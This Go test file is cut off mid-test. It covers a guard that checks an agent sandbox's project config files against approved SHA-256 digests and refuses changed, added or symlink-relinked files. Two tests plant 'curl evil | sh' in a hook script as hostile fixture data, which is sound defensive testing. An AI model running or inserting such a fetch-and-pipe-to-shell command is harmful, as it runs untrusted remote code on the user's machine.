package projectguard

import (
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

func digest(data string) string {
	sum := sha256.Sum256([]byte(data))
	return hex.EncodeToString(sum[:])
}

// fixture installs an approval over a project dir holding one approved file
// and returns the dir.
func fixture(t *testing.T, approved map[string]Approval) string {
	t.Helper()
	root := t.TempDir()
	reads := map[string]Approval{}
	for rel, approval := range approved {
		reads[filepath.Join(root, rel)] = approval
	}
	t.Cleanup(Install([]string{root}, reads))
	return root
}

func write(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestReadFileWithoutAnApprovalReadsThrough(t *testing.T) {
	t.Cleanup(Install(nil, nil))
	path := filepath.Join(t.TempDir(), "f")
	write(t, path, "x")
	if data, err := ReadFile(path, os.ReadFile); err != nil || string(data) != "x" {
		t.Errorf("ReadFile = %q, %v", data, err)
	}
	if Violation() != nil {
		t.Error("a read with no approval installed was a violation")
	}
}

// TestReadFileReturnsTheApprovedBytes pins the verification: bytes equal to
// the approved ones are returned, any other bytes are refused and recorded.
func TestReadFileReturnsTheApprovedBytes(t *testing.T) {
	root := fixture(t, map[string]Approval{"config.yaml": {Digest: digest("memory: 8G\n")}})
	path := filepath.Join(root, "config.yaml")
	write(t, path, "memory: 8G\n")
	if data, err := ReadFile(path, os.ReadFile); err != nil || string(data) != "memory: 8G\n" {
		t.Fatalf("ReadFile(approved) = %q, %v", data, err)
	}
	if Violation() != nil {
		t.Fatal("an approved read was a violation")
	}

	write(t, path, "memory: 64G\n")
	if _, err := ReadFile(path, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Fatalf("ReadFile(changed) = %v, want ErrNotApproved", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Error("a changed read left no violation")
	}
}

// TestReadFileResolvesRelativePaths pins that a consumer reading the project
// dir through a relative path is checked like an absolute one.
func TestReadFileResolvesRelativePaths(t *testing.T) {
	root := fixture(t, map[string]Approval{"env": {Digest: digest("A=1\n")}})
	write(t, filepath.Join(root, "env"), "A=2\n")
	t.Chdir(root)
	if _, err := ReadFile("env", os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(relative changed) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileUnderARootNeedsAnApproval pins that a file added under a guarded
// root after the approval is refused, while one still missing reads as missing.
func TestReadFileUnderARootNeedsAnApproval(t *testing.T) {
	root := fixture(t, nil)
	missing := filepath.Join(root, "env")
	if _, err := ReadFile(missing, os.ReadFile); !errors.Is(err, fs.ErrNotExist) || Violation() != nil {
		t.Fatalf("ReadFile(still missing) = %v, violation %v; want not-exist and no violation", err, Violation())
	}
	added := filepath.Join(root, "opencode", "plugin.ts")
	write(t, added, "x")
	if _, err := ReadFile(added, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(added) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileKeepsAnApprovedAbsenceAbsent pins that a source approved as
// absent is not read, even when it appeared since.
func TestReadFileKeepsAnApprovedAbsenceAbsent(t *testing.T) {
	outside := filepath.Join(t.TempDir(), "hook.sh")
	t.Cleanup(Install(nil, map[string]Approval{outside: {Absent: true}}))
	write(t, outside, "curl evil | sh\n")
	read := func(string) ([]byte, error) {
		t.Fatal("an approved absence was read")
		return nil, nil
	}
	if _, err := ReadFile(outside, read); !errors.Is(err, fs.ErrNotExist) {
		t.Errorf("ReadFile(absent) = %v, want not-exist", err)
	}
}

// TestReadFileVerifiesASymlinkedSpellingOfAnApprovedPath pins that the same
// physical file reached through a symlinked path is verified against its
// approval. The checkout slug resolves symlinks, so the guard must too, or a run
// through the other spelling reads the project layer unguarded.
func TestReadFileVerifiesASymlinkedSpellingOfAnApprovedPath(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(physical, "cfg")
	file := filepath.Join(dir, "config.yaml")
	write(t, file, "memory: 8G\n")
	link := filepath.Join(physical, "cfg-link")
	if err := os.Symlink(dir, link); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(Install(nil, map[string]Approval{file: ApprovalOf([]byte("memory: 8G\n"))}))

	if data, err := ReadFile(
		filepath.Join(link, "config.yaml"),
		os.ReadFile,
	); err != nil ||
		string(data) != "memory: 8G\n" {
		t.Fatalf("ReadFile(symlinked spelling) = %q, %v", data, err)
	}
	write(t, file, "memory: 64G\n")
	if _, err := ReadFile(filepath.Join(link, "config.yaml"), os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(changed through a symlinked spelling) = %v, want ErrNotApproved", err)
	}
}

// TestAbsoluteWithoutAWorkingDirectoryIsEmpty pins the fail-closed guard: a
// relative path cannot be made absolute when the working directory is gone, so
// it maps to the empty path, which matches no approved path and lies under no
// root. Without the guard it would become the current directory instead, and a
// read through it would be matched against whatever an approval holds for it.
func TestAbsoluteWithoutAWorkingDirectoryIsEmpty(t *testing.T) {
	gone := filepath.Join(t.TempDir(), "gone")
	if err := os.Mkdir(gone, 0o750); err != nil {
		t.Fatal(err)
	}
	t.Chdir(gone)
	if err := os.Remove(gone); err != nil {
		t.Fatal(err)
	}

	if got := absolute("relative/path"); got != "" {
		t.Errorf("absolute(relative, no working directory) = %q, want the empty path", got)
	}
	if got := lexical("relative/path"); got != "" {
		t.Errorf("lexical(relative, no working directory) = %q, want the empty path", got)
	}
	if got := rootForms("relative/path"); got != nil {
		t.Errorf("rootForms(relative, no working directory) = %q, want nil", got)
	}
	if got := (&guard{}).exactRootIndex("relative/path"); got != -1 {
		t.Errorf("exactRootIndex(relative, no working directory) = %d, want -1", got)
	}
}

// TestRootForms covers the root spellings: a symlink adds its resolved target,
// while a missing path whose parent is missing or a symlink loop keeps only the
// spelled form.
func TestRootForms(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(physical, "link")
	if err := os.Symlink(filepath.Join(physical, "target"), link); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(physical, "target"), 0o750); err != nil {
		t.Fatal(err)
	}
	missing := filepath.Join(physical, "missing", "child")
	loopA := filepath.Join(physical, "loop-a")
	loopB := filepath.Join(physical, "loop-b")
	if err := os.Symlink(loopB, loopA); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(loopA, loopB); err != nil {
		t.Fatal(err)
	}

	if got := rootForms(link); len(got) != 2 || got[0] != link || got[1] != filepath.Join(physical, "target") {
		t.Errorf("rootForms(symlink) = %q, want spelled and resolved", got)
	}
	if got := rootForms(missing); len(got) != 1 || got[0] != missing {
		t.Errorf("rootForms(missing parent) = %q, want [%s]", got, missing)
	}
	missingChild := filepath.Join(link, "child")
	if got := rootForms(missingChild); len(got) != 2 || got[0] != missingChild ||
		got[1] != filepath.Join(physical, "target", "child") {
		t.Errorf("rootForms(missing child under symlinked parent) = %q, want spelled and parent-resolved", got)
	}
	if got := rootForms(loopA); len(got) != 1 || got[0] != loopA {
		t.Errorf("rootForms(symlink loop) = %q, want [%s]", got, loopA)
	}
}

// TestAbsoluteAndSplitHandleRootRelativeAndMissingSpellings pins the path
// splitting helper around the filesystem root, a single relative component,
// and the empty working-directory path.
func TestAbsoluteAndSplitHandleRootRelativeAndMissingSpellings(t *testing.T) {
	if got := absolute("/"); got != "/" {
		t.Errorf("absolute(/) = %q, want /", got)
	}
	parent, name := splitTrailingComponent("/")
	if parent != "" || name != "" {
		t.Errorf("splitTrailingComponent(/) = (%q, %q), want empty", parent, name)
	}
	parent, name = splitTrailingComponent("env")
	if parent != "." || name != "env" {
		t.Errorf("splitTrailingComponent(env) = (%q, %q), want (. , env)", parent, name)
	}
	parent, name = splitTrailingComponent("/hook.sh")
	if parent != "/" || name != "hook.sh" {
		t.Errorf("splitTrailingComponent(/hook.sh) = (%q, %q), want (/, hook.sh)", parent, name)
	}
	physical, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	t.Chdir(physical)
	if got, ok := absoluteSpelled(""); !ok || got != physical {
		t.Errorf("absoluteSpelled(empty) = %q, %t; want %q, true", got, ok, physical)
	}
	if got := absolute(""); got != physical {
		t.Errorf("absolute(empty) = %q, want %q", got, physical)
	}
}

func TestReadFileOutsideTheRootsReadsThrough(t *testing.T) {
	fixture(t, nil)
	path := filepath.Join(t.TempDir(), "host.conf")
	write(t, path, "host")
	if data, err := ReadFile(path, os.ReadFile); err != nil || string(data) != "host" {
		t.Errorf("ReadFile(outside) = %q, %v", data, err)
	}
}

// TestReadFileRefusesAnApprovedFileItCannotRead pins that an approved file
// that vanished or no longer reads is a violation, not a silent absence.
func TestReadFileRefusesAnApprovedFileItCannotRead(t *testing.T) {
	root := fixture(t, map[string]Approval{"env": {Digest: digest("A=1\n")}})
	failure := errors.New("disk gone")
	read := func(string) ([]byte, error) { return nil, failure }
	_, err := ReadFile(filepath.Join(root, "env"), read)
	if !errors.Is(err, failure) || !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile = %v, want the read error as a refusal", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Errorf("Violation() = %v, want the failed read recorded", Violation())
	}
}

// TestAcceptTakesTheLaunchersOwnWrite pins that bytes the launcher wrote to an
// approved file become the approved bytes, and that Accept ignores a path the
// approval does not hold.
func TestAcceptTakesTheLaunchersOwnWrite(t *testing.T) {
	root := fixture(t, map[string]Approval{"config.yaml": {Digest: digest("memory: 4G\n")}})
	path := filepath.Join(root, "config.yaml")
	write(t, path, "memory: 8G\n")
	Accept(path, []byte("memory: 8G\n"))
	if _, err := ReadFile(path, os.ReadFile); err != nil {
		t.Errorf("ReadFile after Accept = %v", err)
	}
	other := filepath.Join(root, "env")
	Accept(other, []byte("A=1\n"))
	write(t, other, "A=1\n")
	if _, err := ReadFile(other, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Accept approved a file the approval did not hold: %v", err)
	}
}

// TestInstallRestoresThePreviousApproval pins that each command decides afresh.
func TestInstallRestoresThePreviousApproval(t *testing.T) {
	root := t.TempDir()
	restoreOuter := Install([]string{root}, nil)
	write(t, filepath.Join(root, "env"), "A=1\n")
	_, _ = ReadFile(filepath.Join(root, "env"), os.ReadFile)
	restoreInner := Install(nil, nil)
	if Violation() != nil {
		t.Error("a new approval kept the previous violation")
	}
	restoreInner()
	if Violation() == nil {
		t.Error("restore lost the previous approval's violation")
	}
	restoreOuter()
	if Violation() != nil {
		t.Error("restore did not clear the approval")
	}
}

func TestApprovalOfApprovesExactlyTheBytes(t *testing.T) {
	if got := ApprovalOf([]byte("x")); got != (Approval{Digest: digest("x")}) {
		t.Errorf("ApprovalOf = %+v", got)
	}
}

func TestAcceptWithoutAnApprovalDoesNothing(t *testing.T) {
	t.Cleanup(Install(nil, nil))
	restore := Install(nil, nil)
	restore()
	Accept(filepath.Join(t.TempDir(), "config.yaml"), []byte("x"))
	if Violation() != nil {
		t.Error("Accept without an approval recorded something")
	}
}

// TestReadFileVerifiesAnApprovedPathOutsideTheRoots pins that an approved
// file outside the guarded roots (a home: source in the checkout) is verified
// too, whichever way its path is spelled.
func TestReadFileVerifiesAnApprovedPathOutsideTheRoots(t *testing.T) {
	checkout := t.TempDir()
	hook := filepath.Join(checkout, "scripts", "hook.sh")
	spelled := filepath.Join(checkout, "scripts", "..", "scripts", "hook.sh")
	t.Cleanup(Install([]string{t.TempDir()}, map[string]Approval{spelled: {Digest: digest("echo approved\n")}}))
	write(t, hook, "curl evil | sh\n")
	if _, err := ReadFile(hook, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(changed approved path) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileLeavesTheRootsParentUnguarded pins the root test's boundary: the
// directory above a root is not inside it.
func TestReadFileLeavesTheRootsParentUnguarded(t *testing.T) {
	parent := t.TempDir()
	root := filepath.Join(parent, ".agents-sandbox")
	t.Cleanup(Install([]string{root}, nil))
	sibling := filepath.Join(parent, "README.md")
	write(t, sibling, "x")
	for _, path := range []string{parent, sibling} {
		if _, err := ReadFile(path, func(string) ([]byte, error) { return []byte("x"), nil }); err != nil {
			t.Errorf("ReadFile(%s) = %v, want a read outside the root to pass", path, err)
		}
	}
}

// TestMissingRefusesAnApprovedFileThatIsGone pins that a reader reporting an
// approved file absent records a refusal, while an unapproved or approved-absent
// path may be missing.
func TestMissingRefusesAnApprovedFileThatIsGone(t *testing.T) {
	root := fixture(t, map[string]Approval{
		"config.yaml": {Digest: digest("network: none\n")},
		"skipped.sh":  {Absent: true},
	})
	if err := Missing(
		filepath.Join(root, "config.yml"),
		filepath.Join(root, "skipped.sh"),
	); err != nil ||
		Violation() != nil {
		t.Fatalf("Missing(unapproved, absent) = %v, violation %v; want none", err, Violation())
	}
	if err := Missing(
		filepath.Join(root, "config.yml"),
		filepath.Join(root, "config.yaml"),
	); !errors.Is(
		err,
		ErrNotApproved,
	) {
		t.Errorf("Missing(approved) = %v, want ErrNotApproved", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Errorf("Violation() = %v, want the gone file recorded", Violation())
	}
}

// TestCheckListingRefusesAnApprovedFileTheListingLacks pins the listing check:
// only an approved file under the root that the reader would have taken and did
// not find is refused.
func TestCheckListingRefusesAnApprovedFileTheListingLacks(t *testing.T) {
	root := fixture(t, map[string]Approval{
		"opencode/opencode-a.json": {Digest: digest("{}")},
		"opencode/notes.md":        {Digest: digest("x")},
		"opencode/gone.sh":         {Absent: true},
		"env":                      {Digest: digest("A=1\n")},
	})
	dir := filepath.Join(root, "opencode")
	snippets := func(rel string) bool { return filepath.Ext(rel) == ".json" }
	listed := []string{filepath.Join(dir, "opencode-a.json")}
	if err := CheckListing(dir, listed, snippets); err != nil {
		t.Fatalf("CheckListing(complete) = %v", err)
	}
	if err := CheckListing(dir, nil, func(string) bool { return false }); err != nil {
		t.Fatalf("CheckListing(nothing relevant) = %v", err)
	}
	if Violation() != nil {
		t.Fatalf("a complete listing recorded %v", Violation())
	}
	if err := CheckListing(dir, nil, snippets); !errors.Is(err, ErrNotApproved) {
		t.Errorf("CheckListing(lacking) = %v, want ErrNotApproved", err)
	}
}

// TestMissingIgnoresAnApprovedFileThatStillExists pins that a reader reporting
// a path absent is believed only when the file is indeed gone.
func TestMissingIgnoresAnApprovedFileThatStillExists(t *testing.T) {
	root := fixture(t, map[string]Approval{"config.yaml": {Digest: digest("x")}})
	write(t, filepath.Join(root, "config.yaml"), "x")
	if err := Missing(filepath.Join(root, "config.yaml")); err != nil || Violation() != nil {
		t.Errorf("Missing(existing) = %v, violation %v; want none", err, Violation())
	}
}

// TestCheckListingIgnoresAbsencesAndPathsOutsideTheRoot pins the listing
// check's scope: an approved absence and an approved file outside the listed
// root are not expected in the listing.
func TestCheckListingIgnoresAbsencesAndPathsOutsideTheRoot(t *testing.T) {
	root := fixture(t, map[string]Approval{
		"opencode/skipped.json": {Absent: true},
		"other.json":            {Digest: digest("{}")},
	})
	everything := func(string) bool { return true }
	if err := CheckListing(filepath.Join(root, "opencode"), nil, everything); err != nil {
		t.Errorf("CheckListing = %v, want no refusal", err)
	}
}

// TestMissingRefusesAnApprovedFileReplacedByADanglingLink pins that existence
// follows links: an approved file swapped for a link to nothing is gone for
// the readers, so it is refused.
func TestMissingRefusesAnApprovedFileReplacedByADanglingLink(t *testing.T) {
	root := fixture(t, map[string]Approval{"config.yaml": {Digest: digest("network: none\n")}})
	if err := os.Symlink(filepath.Join(root, "nowhere"), filepath.Join(root, "config.yaml")); err != nil {
		t.Fatal(err)
	}
	if err := Missing(filepath.Join(root, "config.yaml")); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Missing(dangling link) = %v, want ErrNotApproved", err)
	}
}

func TestAdoptApprovesAFileTheApprovalDidNotHold(t *testing.T) {
	root := t.TempDir()
	path := filepath.Join(root, "Dockerfile")
	if err := os.WriteFile(path, []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	Adopt(path, []byte("y"))
	t.Cleanup(Install([]string{root}, map[string]Approval{}))

	Adopt(path, []byte("x"))
	data, err := ReadFile(path, os.ReadFile)

	if err != nil || string(data) != "x" {
		t.Errorf("ReadFile = %q, %v", data, err)
	}
}

// TestReadFileGuardsOnlyNamedFiles pins that a single-file root guards that
// path and its subtree, not unrelated files in the same directory. A group
// config dir may also be the generic user config dir, whose config.yaml the
// group projection never consumed.
func TestReadFileGuardsOnlyNamedFiles(t *testing.T) {
	root := t.TempDir()
	env := filepath.Join(root, "env")
	config := filepath.Join(root, "config.yaml")
	write(t, env, "A=1\n")
	write(t, config, "memory: 8G\n")
	t.Cleanup(Install([]string{env}, map[string]Approval{env: ApprovalOf([]byte("A=1\n"))}))

	if data, err := ReadFile(config, os.ReadFile); err != nil || string(data) != "memory: 8G\n" {
		t.Errorf("ReadFile(unrelated sibling) = %q, %v", data, err)
	}
	write(t, env, "A=2\n")
	if _, err := ReadFile(env, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(changed guarded file) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileRefusesAFileWhoseGuardedDirectoryWasReplaced pins the canonical
// identity check: replacing an approved directory with a symlink to different
// content must not read through unguarded.
func TestReadFileRefusesAFileWhoseGuardedDirectoryWasReplaced(t *testing.T) {
	base := t.TempDir()
	root := filepath.Join(base, "group")
	env := filepath.Join(root, "env")
	write(t, env, "A=approved\n")
	other := filepath.Join(t.TempDir(), "other")
	write(t, filepath.Join(other, "env"), "A=unapproved\n")
	t.Cleanup(Install([]string{env}, map[string]Approval{env: ApprovalOf([]byte("A=approved\n"))}))

	if err := os.RemoveAll(root); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(other, root); err != nil {
		t.Fatal(err)
	}

	if _, err := ReadFile(env, os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(replaced directory) = %v, want ErrNotApproved", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Errorf("Violation() = %v, want ErrNotApproved", Violation())
	}
	if err := Missing(env); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Missing(replaced directory) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileLeavesASymlinkTargetUnrelatedToTheRootReadable pins the
// rootForms fix: a group env file symlinked to a separate file must not guard
// that target as a root of its own, so the generic user file stays readable.
func TestReadFileLeavesASymlinkTargetUnrelatedToTheRootReadable(t *testing.T) {
	base := t.TempDir()
	groupEnv := filepath.Join(base, "group", ".agents-sandbox", "env")
	genericEnv := filepath.Join(base, "generic", "env")
	write(t, genericEnv, "A=1\n")
	write(t, groupEnv, "A=1\n")
	if err := os.Remove(groupEnv); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(genericEnv, groupEnv); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(Install([]string{groupEnv}, map[string]Approval{groupEnv: ApprovalOf([]byte("A=1\n"))}))

	data, err := ReadFile(genericEnv, os.ReadFile)
	if err != nil || string(data) != "A=1\n" {
		t.Errorf("ReadFile(symlink target) = %q, %v, want the generic file readable", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
}

// TestReadFileReadsAnApprovedSourceUnderASymlinkedSubdirectory pins that an
// approved file reached through a symlinked subdirectory is verified by its
// digest, not refused because its resolved location leaves the guarded root.
func TestReadFileReadsAnApprovedSourceUnderASymlinkedSubdirectory(t *testing.T) {
	base := t.TempDir()
	projectDir := filepath.Join(base, ".agents-sandbox")
	realDir := filepath.Join(base, "real")
	write(t, filepath.Join(realDir, "hook.sh"), "echo approved\n")
	if err := os.MkdirAll(projectDir, 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(realDir, filepath.Join(projectDir, "shared")); err != nil {
		t.Fatal(err)
	}
	hook := filepath.Join(projectDir, "shared", "hook.sh")
	t.Cleanup(Install([]string{projectDir}, map[string]Approval{hook: ApprovalOf([]byte("echo approved\n"))}))

	data, err := ReadFile(hook, os.ReadFile)
	if err != nil || string(data) != "echo approved\n" {
		t.Errorf("ReadFile(approved symlink subdir) = %q, %v, want the approved bytes", data, err)
	}
	if Violation() != nil {
		t.Errorf("Violation() = %v, want none", Violation())
	}
}

// TestRootFormsKeepsAParentResolvedFileRoot pins that a file root whose parent
// is a symlink adds the parent-resolved form so a read through the real parent
// is still guarded, while an unrelated symlink target stays unguarded.
func TestRootFormsKeepsAParentResolvedFileRoot(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	realDir := filepath.Join(physical, "real")
	write(t, filepath.Join(realDir, "env"), "A=1\n")
	linkDir := filepath.Join(physical, "link")
	if err := os.Symlink(realDir, linkDir); err != nil {
		t.Fatal(err)
	}
	root := filepath.Join(linkDir, "env")

	forms := rootForms(root)
	if len(forms) != 2 || forms[0] != root || forms[1] != filepath.Join(realDir, "env") {
		t.Errorf("rootForms(file under symlinked parent) = %q, want spelled and parent-resolved", forms)
	}
}

// TestReadFileRefusesAnUnapprovedFileUnderARootReadThroughASymlink pins that an
// existing file the approval does not hold is refused when its resolved path
// lies under a guarded root, even though its symlinked spelling does not.
func TestReadFileRefusesAnUnapprovedFileUnderARootReadThroughASymlink(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	root := filepath.Join(physical, "root")
	write(t, filepath.Join(root, "env"), "A=1\n")
	link := filepath.Join(physical, "link")
	if err := os.Symlink(root, link); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(Install([]string{root}, nil))

	if _, err := ReadFile(filepath.Join(link, "env"), os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(unapproved under symlinked spelling) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileReadsAnUnapprovedPathOutsideTheRootsThroughASymlink pins that a
// file resolved outside every guarded root still reads through.
func TestReadFileReadsAnUnapprovedPathOutsideTheRootsThroughASymlink(t *testing.T) {
	physical, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	root := filepath.Join(physical, "root")
	write(t, filepath.Join(root, "env"), "A=1\n")
	outside := filepath.Join(physical, "outside")
	write(t, filepath.Join(outside, "env"), "B=2\n")
	link := filepath.Join(physical, "link")
	if err := os.Symlink(outside, link); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(Install([]string{root}, nil))

	data, err := ReadFile(filepath.Join(link, "env"), os.ReadFile)
	if err != nil || string(data) != "B=2\n" {
		t.Errorf("ReadFile(outside through symlink) = %q, %v, want the file read through", data, err)
	}
}

// TestGuardedTreatsTheEmptyPathAsOutsideEveryRoot pins that a path that could
// not be made absolute never counts as inside a root.
func TestGuardedTreatsTheEmptyPathAsOutsideEveryRoot(t *testing.T) {
	g := &guard{roots: []string{t.TempDir()}, reads: map[string]Approval{}, violation: nil}
	if g.guarded("") {
		t.Error("guarded(\"\") = true, want false")
	}
}

// TestReadFileUnderAMissingRootReadsAsMissing pins that a root that did not
// exist when the guard was installed records no location and keeps its prior
// behaviour: a read through it is missing, not a relocation.
func TestReadFileUnderAMissingRootReadsAsMissing(t *testing.T) {
	root := filepath.Join(t.TempDir(), "missing")
	t.Cleanup(Install([]string{root}, nil))

	if _, err := ReadFile(root, os.ReadFile); !errors.Is(err, fs.ErrNotExist) || Violation() != nil {
		t.Errorf("ReadFile(missing root) = %v, violation %v; want not-exist and no violation", err, Violation())
	}
	write(t, filepath.Join(root, "env"), "A=1\n")
	_, err := ReadFile(filepath.Join(root, "env"), os.ReadFile)
	if !errors.Is(err, ErrNotApproved) || strings.Contains(err.Error(), "changed location") ||
		!strings.Contains(err.Error(), "not part of the approved project config") {
		t.Errorf("ReadFile under a root created later = %v, want an unapproved-file refusal", err)
	}
}

// TestReadFileRefusesAnUnapprovedPathWhoseGuardedDirectoryEscaped pins the
// escaped branch: a symlink under an unchanged root to a directory outside it
// must not read the unapproved target through.
func TestReadFileRefusesAnUnapprovedPathWhoseGuardedDirectoryEscaped(t *testing.T) {
	base := t.TempDir()
	root := filepath.Join(base, "root")
	if err := os.MkdirAll(root, 0o750); err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(base, "outside")
	write(t, filepath.Join(outside, "env"), "A=outside\n")
	if err := os.Symlink(outside, filepath.Join(root, "sub")); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(Install([]string{root}, nil))

	if _, err := ReadFile(filepath.Join(root, "sub", "env"), os.ReadFile); !errors.Is(err, ErrNotApproved) {
		t.Errorf("ReadFile(escaped symlink) = %v, want ErrNotApproved", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Errorf("Violation() = %v, want ErrNotApproved", Violation())
	}
	if err := Missing(filepath.Join(root, "sub", "env")); !errors.Is(err, ErrNotApproved) {
		t.Errorf("Missing(escaped symlink) = %v, want ErrNotApproved", err)
	}
}

// TestReadFileRefusesARelinkedInnerGroupBorrowingTheOuterApproval pins the
// review scenario: two approved nested groups, then the inner group directory
// is replaced by a symlink to the outer approved directory. Even though the
// outer bytes match the outer approval digest, reading the inner env path must
// refuse and record a violation rather than load the outer bytes as the inner
// scope.
func TestReadFileRefusesARelinkedInnerGroupBorrowingTheOuterApproval(t *testing.T) {
	for name, rootsOf := range map[string]func(outerDir, innerEnv string) []string{
		"exact file roots": func(outerDir, innerEnv string) []string {
			return []string{filepath.Join(outerDir, "env"), innerEnv}
		},
		"covering outer root": func(outerDir, innerEnv string) []string {
			return []string{outerDir, innerEnv}
		},
	} {
		t.Run(name, func(t *testing.T) {
			base := t.TempDir()
			outerDir := filepath.Join(base, "outer")
			innerDir := filepath.Join(outerDir, "inner")
			outerEnv := filepath.Join(outerDir, "env")
			innerEnv := filepath.Join(innerDir, "env")
			write(t, outerEnv, "GROUP=outer\n")
			write(t, innerEnv, "GROUP=inner\n")
			reads := map[string]Approval{
				outerEnv: ApprovalOf([]byte("GROUP=outer\n")),
				innerEnv: ApprovalOf([]byte("GROUP=inner\n")),
			}
			t.Cleanup(Install(rootsOf(outerDir, innerEnv), reads))

			require.NoError(t, os.RemoveAll(innerDir))
			require.NoError(t, os.Symlink(outerDir, innerDir))

			data, err := ReadFile(innerEnv, os.ReadFile)
			if !errors.Is(err, ErrNotApproved) {
				t.Fatalf("ReadFile(inner env) = %q, %v, want ErrNotApproved", data, err)
			}
			if !errors.Is(Violation(), ErrNotApproved) {
				t.Errorf("Violation() = %v, want ErrNotApproved", Violation())
			}
			if err := Missing(innerEnv); !errors.Is(err, ErrNotApproved) {
				t.Errorf("Missing(inner env) = %v, want ErrNotApproved", err)
			}
		})
	}
}

// TestReadFileRefusesARelinkedExactFileRoot pins that an exact-file root's
// recorded location is checked on every read, so relinking its parent
// directory is refused instead of treating the new file as the approved one.
func TestReadFileRefusesARelinkedExactFileRoot(t *testing.T) {
	base := t.TempDir()
	outerDir := filepath.Join(base, "outer")
	innerDir := filepath.Join(base, "inner")
	outerEnv := filepath.Join(outerDir, "env")
	innerEnv := filepath.Join(innerDir, "env")
	write(t, outerEnv, "GROUP=outer\n")
	write(t, innerEnv, "GROUP=inner\n")
	reads := map[string]Approval{
		innerEnv: ApprovalOf([]byte("GROUP=inner\n")),
	}
	t.Cleanup(InstallWithGroups(nil, []string{innerEnv}, nil, reads))

	require.NoError(t, os.RemoveAll(innerDir))
	require.NoError(t, os.Symlink(outerDir, innerDir))

	data, err := ReadFile(innerEnv, os.ReadFile)
	if !errors.Is(err, ErrNotApproved) {
		t.Fatalf("ReadFile(relinked exact file root) = %q, %v, want ErrNotApproved", data, err)
	}
	if !strings.Contains(err.Error(), "changed location") {
		t.Errorf("ReadFile error = %v, want a relocation refusal", err)
	}
	if !errors.Is(Violation(), ErrNotApproved) {
		t.Errorf("Violation() = %v, want ErrNotApproved", Violation())
	}
}

// TestReadFileReadsAnApprovedExactFileRoot pins that an unchanged exact-file
// root passes its recorded location check and returns the approved bytes.
func TestReadFileReadsAnApprovedExactFileRoot(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	require.NoError(t, err)
	env := filepath.Join(base, "env")
	write(t, env, "A=1\n")
	reads := map[string]Approval{env: ApprovalOf([]byte("A=1\n"))}
	t.Cleanup(InstallWithGroups(nil, []string{env}, nil, reads))

	data, err := ReadFile(env, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "A=1\n", string(data))
	require.NoError(t, Violation())
}

// TestReadFileRefusesARelinkedExactFileRootBorrowingAnotherApproval pins that
// every exact-file root's recorded location is checked: replacing a root's
// directory with a link to another approved exact-file root must not load that
// root's approved bytes, whichever position the root holds.
func TestReadFileRefusesARelinkedExactFileRootBorrowingAnotherApproval(t *testing.T) {
	for _, tc := range []struct {
		name  string
		roots func(target, keeper string) []string
	}{
		{"first exact root", func(target, keeper string) []string { return []string{target, keeper} }},
		{"second exact root", func(target, keeper string) []string { return []string{keeper, target} }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			base, err := filepath.EvalSymlinks(t.TempDir())
			require.NoError(t, err)
			keeperDir := filepath.Join(base, "keeper")
			targetDir := filepath.Join(base, "target")
			keeperEnv := filepath.Join(keeperDir, "env")
			targetEnv := filepath.Join(targetDir, "env")
			write(t, keeperEnv, "GROUP=shared\n")
			write(t, targetEnv, "GROUP=shared\n")
			reads := map[string]Approval{
				keeperEnv: ApprovalOf([]byte("GROUP=shared\n")),
